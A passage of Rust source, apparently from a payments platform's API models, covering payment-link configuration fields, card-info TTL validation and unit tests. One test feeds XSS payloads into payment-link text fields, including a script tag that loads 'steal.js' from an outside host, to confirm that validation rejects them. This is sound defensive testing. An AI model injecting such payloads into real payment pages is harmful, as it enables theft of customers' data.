    /// Custom merchant name for payment link
    pub seller_name: String,
    /// The layout of the payment form, for example `accordion`.
    pub sdk_layout: String,
    /// Display only the sdk for payment link
    pub display_sdk_only: bool,
    /// Enable saved payment method option for payment link
    pub enabled_saved_payment_method: bool,
    /// Hide card nickname field option for payment link
    pub hide_card_nickname_field: bool,
    /// Show card form by default for payment link
    pub show_card_form_by_default: bool,
    /// A list of allowed domains (glob patterns) where this link can be embedded / opened from
    pub allowed_domains: Option<HashSet<String>>,
    /// Dynamic details related to merchant to be rendered in payment link
    #[xss_clean(recurse)]
    pub transaction_details: Option<Vec<PaymentLinkTransactionDetails>>,
    /// Configurations for the background image for details section
    pub background_image: Option<PaymentLinkBackgroundImageConfig>,
    /// Custom layout for details section
    #[schema(value_type = Option<PaymentLinkDetailsLayout>, example = "layout1")]
    pub details_layout: Option<api_enums::PaymentLinkDetailsLayout>,
    /// Toggle for HyperSwitch branding visibility
    pub branding_visibility: Option<bool>,
    /// Text for payment link's handle confirm button
    pub payment_button_text: Option<String>,
    /// Text for customizing message for card terms
    pub custom_message_for_card_terms: Option<String>,
    /// Text for customizing message for different Payment Method Types
    #[schema(value_type = Option<PaymentMethodsConfig>)]
    pub custom_message_for_payment_method_types:
        Option<common_types::payments::PaymentMethodsConfig>,
    /// Custom background colour for payment link's handle confirm button
    pub payment_button_colour: Option<String>,
    /// Skip the status screen after payment completion
    pub skip_status_screen: Option<bool>,
    /// Custom text colour for payment link's handle confirm button
    pub payment_button_text_colour: Option<String>,
    /// Custom background colour for the payment link
    pub background_colour: Option<String>,
    /// Custom style rules for the payment form.
    pub sdk_ui_rules: Option<HashMap<String, HashMap<String, String>>>,
    /// Payment link configuration rules
    pub payment_link_ui_rules: Option<HashMap<String, HashMap<String, String>>>,
    /// Flag to enable the button only when the payment form is ready for submission
    pub enable_button_only_on_form_ready: bool,
    /// Optional header for the SDK's payment form
    pub payment_form_header_text: Option<String>,
    /// Label type in the SDK's payment form
    #[schema(value_type = Option<PaymentLinkSdkLabelType>, example = "floating")]
    pub payment_form_label_type: Option<api_enums::PaymentLinkSdkLabelType>,
    /// Boolean for controlling whether or not to show the explicit consent for storing cards
    #[schema(value_type = Option<PaymentLinkShowSdkTerms>, example = "always")]
    pub show_card_terms: Option<api_enums::PaymentLinkShowSdkTerms>,
    /// Boolean to control payment button text for setup mandate calls
    pub is_setup_mandate_flow: Option<bool>,
    /// Hex color for the CVC icon during error state
    pub color_icon_card_cvc_error: Option<String>,
    /// Flag to display the merchant name in the payment link
    pub show_merchant_name: Option<bool>,
    /// Custom text for the separator shown between wallet and card payment method sections
    pub payment_methods_separator_text: Option<String>,
    /// Duration in seconds before the status page auto-redirects to the return URL.
    /// Set to 0 to disable auto-redirect. Maximum value is 900 seconds. Defaults to 5 seconds.
    pub redirect_delay_seconds: Option<u32>,
}

#[derive(Debug, Clone, serde::Serialize, serde::Deserialize, PartialEq, Eq)]
pub struct ExtendedCardInfoChoice {
    pub enabled: bool,
}

impl common_utils::events::ApiEventMetric for ExtendedCardInfoChoice {}

#[derive(Debug, Clone, serde::Serialize, serde::Deserialize, PartialEq, Eq)]
pub struct ConnectorAgnosticMitChoice {
    pub enabled: bool,
}

impl common_utils::events::ApiEventMetric for ConnectorAgnosticMitChoice {}

impl common_utils::events::ApiEventMetric for payment_methods::PaymentMethodMigrate {}

#[derive(Debug, Clone, serde::Serialize, serde::Deserialize, ToSchema)]
pub struct ExtendedCardInfoConfig {
    /// Merchant public key
    #[schema(value_type = String)]
    pub public_key: Secret<String>,
    /// TTL for extended card info
    #[schema(default = 900, maximum = 7200, value_type = u16)]
    #[serde(default)]
    pub ttl_in_secs: TtlForExtendedCardInfo,
}

#[derive(Debug, serde::Serialize, Clone)]
pub struct TtlForExtendedCardInfo(u16);

impl Default for TtlForExtendedCardInfo {
    fn default() -> Self {
        Self(consts::DEFAULT_TTL_FOR_EXTENDED_CARD_INFO)
    }
}

impl<'de> Deserialize<'de> for TtlForExtendedCardInfo {
    fn deserialize<D>(deserializer: D) -> Result<Self, D::Error>
    where
        D: serde::Deserializer<'de>,
    {
        let value = u16::deserialize(deserializer)?;

        // Check if value exceeds the maximum allowed
        if value > consts::MAX_TTL_FOR_EXTENDED_CARD_INFO {
            Err(serde::de::Error::custom(
                "ttl_in_secs must be less than or equal to 7200 (2hrs)",
            ))
        } else {
            Ok(Self(value))
        }
    }
}

impl std::ops::Deref for TtlForExtendedCardInfo {
    type Target = u16;
    fn deref(&self) -> &Self::Target {
        &self.0
    }
}

#[cfg(feature = "v2")]
#[derive(Debug)]
pub struct MCACGraphData {
    pub connector_name: common_enums::connector_enums::Connector,
    pub payment_methods_enabled: Option<Vec<common_types::payment_methods::PaymentMethodsEnabled>>,
}

#[cfg(feature = "v1")]
#[derive(Debug, Deserialize)]
pub struct MCACGraphData {
    pub connector_name: String,
    pub payment_methods_enabled: Option<Vec<PaymentMethodsEnabled>>,
}

#[cfg(test)]
mod tests {
    use super::*;

    fn assert_payment_response_hash_key_validation<T: serde::de::DeserializeOwned>(
        request: serde_json::Value,
    ) {
        assert!(serde_json::from_value::<T>(request.clone()).is_ok());

        let mut with_key = request;
        with_key
            .as_object_mut()
            .expect("request must be a JSON object")
            .insert("payment_response_hash_key".into(), serde_json::Value::Null);
        assert!(serde_json::from_value::<T>(with_key.clone()).is_ok());

        for key in [String::new(), "a".repeat(4), "a".repeat(31), "é".repeat(16)] {
            *with_key
                .get_mut("payment_response_hash_key")
                .expect("signing key field must be present") = serde_json::json!(key);
            let error = serde_json::from_value::<T>(with_key.clone())
                .err()
                .expect("short signing keys must be rejected");
            assert!(error
                .to_string()
                .contains("payment_response_hash_key must be at least 32 characters long"));
        }

        for key in ["a".repeat(32), "a".repeat(64), "é".repeat(32)] {
            *with_key
                .get_mut("payment_response_hash_key")
                .expect("signing key field must be present") = serde_json::json!(key);
            assert!(serde_json::from_value::<T>(with_key.clone()).is_ok());
        }
    }

    #[cfg(feature = "v1")]
    #[test]
    fn merchant_requests_validate_payment_response_hash_key_length() {
        let request = serde_json::json!({ "merchant_id": "merchant_hash_key_test" });
        assert_payment_response_hash_key_validation::<MerchantAccountCreate>(request.clone());
        assert_payment_response_hash_key_validation::<MerchantAccountUpdate>(request);
    }

    #[test]
    fn profile_requests_validate_payment_response_hash_key_length() {
        let request = serde_json::json!({ "profile_name": "Signing key test" });
        assert_payment_response_hash_key_validation::<ProfileCreate>(request.clone());
        assert_payment_response_hash_key_validation::<ProfileUpdate>(request);
    }

    #[test]
    fn empty_webhook_url_fails_validation_while_omission_preserves_the_destination() {
        let existing: WebhookDetailsResponse = serde_json::from_value(serde_json::json!({
            "webhook_url": "https://merchant.example.com/hook"
        }))
        .expect("configured webhook");

        assert!(
            serde_json::from_value::<WebhookDetailsRequest>(serde_json::json!({
                "webhook_url": ""
            }))
            .is_err()
        );

        let omitted: WebhookDetailsRequest = serde_json::from_value(serde_json::json!({
            "payment_succeeded_enabled": true
        }))
        .expect("partial webhook update");
        let retained =
            serde_json::to_value(existing.merge(omitted.into())).expect("retained webhook");
        assert_eq!(
            retained.get("webhook_url"),
            Some(&serde_json::json!("https://merchant.example.com/hook"))
        );
    }

    #[test]
    fn test_payment_link_config_request_validation() {
        // Safe input should validate successfully
        let safe_request = PaymentLinkConfigRequest {
            theme: Some("#4E6ADD".to_string()),
            logo: Some("https://example.com/logo.png".to_string()),
            seller_name: Some("Safe Merchant Name".to_string()),
            sdk_layout: None,
            display_sdk_only: None,
            enabled_saved_payment_method: None,
            hide_card_nickname_field: None,
            show_card_form_by_default: None,
            transaction_details: None,
            background_image: None,
            details_layout: None,
            payment_button_text: Some("Pay Now".to_string()),
            custom_message_for_card_terms: Some("Agree to terms".to_string()),
            custom_message_for_payment_method_types: None,
            payment_button_colour: None,
            skip_status_screen: None,
            payment_button_text_colour: None,
            background_colour: None,
            sdk_ui_rules: None,
            payment_link_ui_rules: None,
            enable_button_only_on_form_ready: None,
            payment_form_header_text: Some("Header Text".to_string()),
            payment_form_label_type: None,
            show_card_terms: None,
            is_setup_mandate_flow: None,
            color_icon_card_cvc_error: None,
            show_merchant_name: None,
            payment_methods_separator_text: None,
            redirect_delay_seconds: None,
        };
        assert!(safe_request.validate().is_ok());

        // Dangerous input in seller_name should fail validation
        let unsafe_seller = PaymentLinkConfigRequest {
            seller_name: Some(
                "S\"/><script src=//p.jesse-yang.com/steal.js></script><meta x=\"".to_string(),
            ),
            ..safe_request.clone()
        };
        assert!(unsafe_seller.validate().is_err());

        // Dangerous input in payment_button_text should fail validation
        let unsafe_button = PaymentLinkConfigRequest {
            payment_button_text: Some("<script>alert(1)</script>".to_string()),
            ..safe_request.clone()
        };
        assert!(unsafe_button.validate().is_err());

        // Dangerous input in custom_message_for_card_terms should fail validation
        let unsafe_terms = PaymentLinkConfigRequest {
            custom_message_for_card_terms: Some(
                "Agree to <img src=x onerror=alert(1)> terms".to_string(),
            ),
            ..safe_request.clone()
        };
        assert!(unsafe_terms.validate().is_err());

        // Dangerous input in payment_form_header_text should fail validation
        let unsafe_header = PaymentLinkConfigRequest {
            payment_form_header_text: Some("Header <iframe src=javascript:alert(1)>".to_string()),
            ..safe_request.clone()
        };
        assert!(unsafe_header.validate().is_err());
    }

    #[test]
    fn test_network_tokenization_credentials_response_hides_secrets() {
        let credentials = NetworkTokeizationProviderCredentials::InternalNetworkTokenService(
            InternalNetworkTokenizationCredentials {
                token_service_api_key: Secret::new("api_key_1234".to_string()),
                public_key: Secret::new("public_key".to_string()),
                private_key: Secret::new("private_key".to_string()),
                key_id: Secret::new("key_id".to_string()),
                token_service_merchant_id: Some("merchant_1".to_string()),
            },
        );

        assert_eq!(
            serde_json::to_value(NetworkTokenizationCredentialsResponse::from(credentials)).ok(),
            Some(serde_json::json!({
                "internal_network_token_service": {
                    "token_service_api_key_last_four": "1234"
                }
            }))
        );
    }
}
